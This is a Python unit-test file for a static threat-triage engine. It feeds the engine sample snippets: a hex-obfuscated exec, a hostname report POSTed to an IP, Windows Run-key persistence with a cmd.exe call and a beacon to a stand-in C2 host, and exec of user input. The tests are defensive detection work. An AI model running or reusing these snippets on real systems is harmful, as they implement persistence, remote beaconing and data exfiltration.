"""
Unit tests for ThreatTriageEngine (SOC-Friendly Static Program Intent & Threat Triage).
Tests:
1. Benign obfuscated code (e.g. XOR/Hex reducing to print or greeting) -> LIKELY BENIGN
2. Discovery + Outbound HTTP POST -> SUSPICIOUS
3. Persistence + Shell execution + Network -> LIKELY MALICIOUS
4. Dynamic runtime inputs (input(), sys.argv) -> INCONCLUSIVE
5. No empty indicator categories rendered (URLs, IPs, etc.)
6. Integration with PipelineService
"""

import pytest
from backend.app.services.pipeline_service import PipelineService
from backend.app.semantic.threat_triage_engine import ThreatTriageEngine


def test_triage_benign_greet():
    """Verify Section 52 sample (hex-encoded greet) is triaged as LIKELY BENIGN with HIGH confidence."""
    source_code = """_0x4a2c = "Alice"

_0xb1f9 = lambda _0x3e1d: exec(
    bytes.fromhex(
        "646566206772656574286e616d65293a0a202020206d657373616765203d20662257656c636f6d65206261636b2c207b6e616d657d21220a202020207072696e74286d657373616765290a6772656574285f30783365316429"
    ).decode("utf-8")
)

_0xb1f9(_0x4a2c)
"""
    result = PipelineService.execute_analysis(source_code=source_code, filename="test_greet.py")
    assert "threat_assessment" in result
    triage = result["threat_assessment"]

    assert triage["classification"] == "LIKELY BENIGN"
    assert triage["analysis_confidence"] == "HIGH"
    assert "greeting" in triage["intent_summary"].lower() or "print" in triage["intent_summary"].lower() or "message" in triage["intent_summary"].lower()
    assert len(triage["key_activities"]) >= 2
    assert "Static assessment only" in triage["disclaimer"]


def test_triage_suspicious_discovery_and_exfil():
    """Verify Discovery + Outbound HTTP is triaged as SUSPICIOUS."""
    source_code = """
import socket
import requests

host = socket.gethostname()
data = {"machine": host, "status": "active"}
requests.post("http://192.168.1.100/report", json=data)
"""
    result = PipelineService.execute_analysis(source_code=source_code, filename="test_exfil.py")
    assert "threat_assessment" in result
    triage = result["threat_assessment"]

    assert triage["classification"] == "SUSPICIOUS"
    assert len(triage["why_flagged"]) > 0
    assert any("discovery" in f.lower() or "information" in f.lower() or "hostname" in f.lower() for f in triage["why_flagged"] + [triage["intent_summary"]])
    assert "http://192.168.1.100/report" in triage["indicators"].get("urls", []) or "192.168.1.100" in triage["indicators"].get("ips", [])


def test_triage_malicious_persistence_and_exec():
    """Verify Persistence + Process Execution + Network is triaged as LIKELY MALICIOUS."""
    source_code = """
import winreg
import subprocess
import requests

key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, "Software\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Run", 0, winreg.KEY_SET_VALUE)
winreg.SetValueEx(key, "Updater", 0, winreg.REG_SZ, "cmd.exe /c start")
winreg.CloseKey(key)

subprocess.run(["cmd.exe", "/c", "calc.exe"])
requests.post("https://c2.evil-domain.com/beacon", data={"id": 123})
"""
    result = PipelineService.execute_analysis(source_code=source_code, filename="test_persistence.py")
    assert "threat_assessment" in result
    triage = result["threat_assessment"]

    assert triage["classification"] == "LIKELY MALICIOUS"
    assert any("persistence" in f.lower() or "shell" in f.lower() or "command" in f.lower() for f in triage["why_flagged"])


def test_triage_inconclusive_runtime_input():
    """Verify runtime-dependent input is triaged as INCONCLUSIVE with explicit uncertainty."""
    source_code = """
user_cmd = input("Enter command: ")
exec(user_cmd)
"""
    result = PipelineService.execute_analysis(source_code=source_code, filename="test_runtime.py")
    assert "threat_assessment" in result
    triage = result["threat_assessment"]

    assert triage["classification"] == "INCONCLUSIVE"
    assert len(triage["uncertainties"]) > 0
    assert any("runtime" in u.lower() or "input" in u.lower() for u in triage["uncertainties"])


def test_no_empty_indicator_keys():
    """Ensure clean indicator representation: only non-empty categories are present in indicators dictionary."""
    source_code = """
x = 10
y = 20
print(x + y)
"""
    result = PipelineService.execute_analysis(source_code=source_code, filename="test_clean.py")
    triage = result["threat_assessment"]
    # Indicators should be empty dictionary or only contain populated lists
    for k, v in triage["indicators"].items():
        assert len(v) > 0, f"Indicator category {k} is empty list instead of omitted"
